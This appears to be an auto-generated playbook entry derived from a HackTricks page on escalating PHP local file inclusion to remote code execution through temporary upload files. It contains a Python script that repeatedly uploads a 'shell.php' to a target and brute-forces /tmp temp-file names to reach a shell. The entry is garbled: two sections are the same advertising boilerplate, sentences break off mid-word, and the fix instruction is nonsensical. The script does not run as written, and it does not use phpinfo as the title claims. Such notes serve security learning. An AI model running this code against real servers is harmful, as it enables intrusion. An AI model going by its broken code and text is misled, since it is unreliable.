# lfi2rce via phpinfo

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FC6EDDE8BA8E2186`
> Repository: shishirsub10/hacktricks
> Original path: pentesting-web/file-inclusion/lfi2rce-via-phpinfo.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/file-inclusion/lfi2rce-via-phpinfo.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `lfi`
**Platform:** Unknown
**Difficulty:** 

## Description

Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @carlospolopm. Share your hacking tricks by submitting PRs to the HackTricks and HackTricks Cloud github repos. To exploit this vulnerability you need: A LFI vulnerability, a page where phpinfo() is displayed, "file\_uploads = on" and the server has to be able to write in the "/tmp" directory. https://www.insomniasec.com/downloads/publications/phpinfolfi.py Tutorial HTB: https://www.youtube.com/watch?v=rs4zEwONzzk\&t=600s You need to fix the exploit (change => for =>). To do so you can do

## Concept

Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @carlospolopm. Share your hacking tricks by submitting PRs to the HackTricks and HackTricks Cloud github repos. To exploit this vulnerability you need: A LFI vulnerability, a page where phpinfo() is displayed, "file\_uploads = on" and the server has to be able to write in the "/tmp" directory. https://www.insomniasec.com/downloads/publications/phpinfolfi.py Tutorial HTB: https://www.youtube.com/watch?v=rs4zEwONzzk\&t=600s You need to fix the exploit (change => for =>). To do so you can do

## Objective

Reproduce the documented solution for lfi2rce via phpinfo and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Theory

## Tools

python, file

## Phases

### analysis: Theory

If uploads are allowed in PHP and you try to upload a file, this files is stored in a temporal directory until the server has finished processing the request, then this temporary files is deleted. Then, if have found a LFI vulnerability in the web server you can try to guess the name of the temporary file created and exploit a RCE accessing the temporary file before it is deleted. In Windows the files are usually stored in C:\Windows\temp\php In linux the name of the file use to be random and lo

```python
import itertools
import requests
import sys

print('[+] Trying to win the race')
f = {'file': open('shell.php', 'rb')}
for _ in range(4096 * 4096):
    requests.post('http://target.com/index.php?c=index.php', f)

print('[+] Bruteforcing the inclusion')
for fname in itertools.combinations(string.ascii_letters + string.digits, 6):
    url = 'http://target.com/index.php?c=/tmp/php' + fname
    r = requests.get(url)
    if 'load average' in r.text:  # <?php echo system('uptime');
        print('[+] We have got a shell: ' + url)
        sys.exit(0)

print('[x] Something went wrong, please try again')
```

**Expected:** returned (where the name of the temporary file is) and try to access the temp file before the php server deletes the file exploiting a LFI vulnerability.

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `pentesting-web/file-inclusion/lfi2rce-via-phpinfo.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/file-inclusion/lfi2rce-via-phpinfo.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
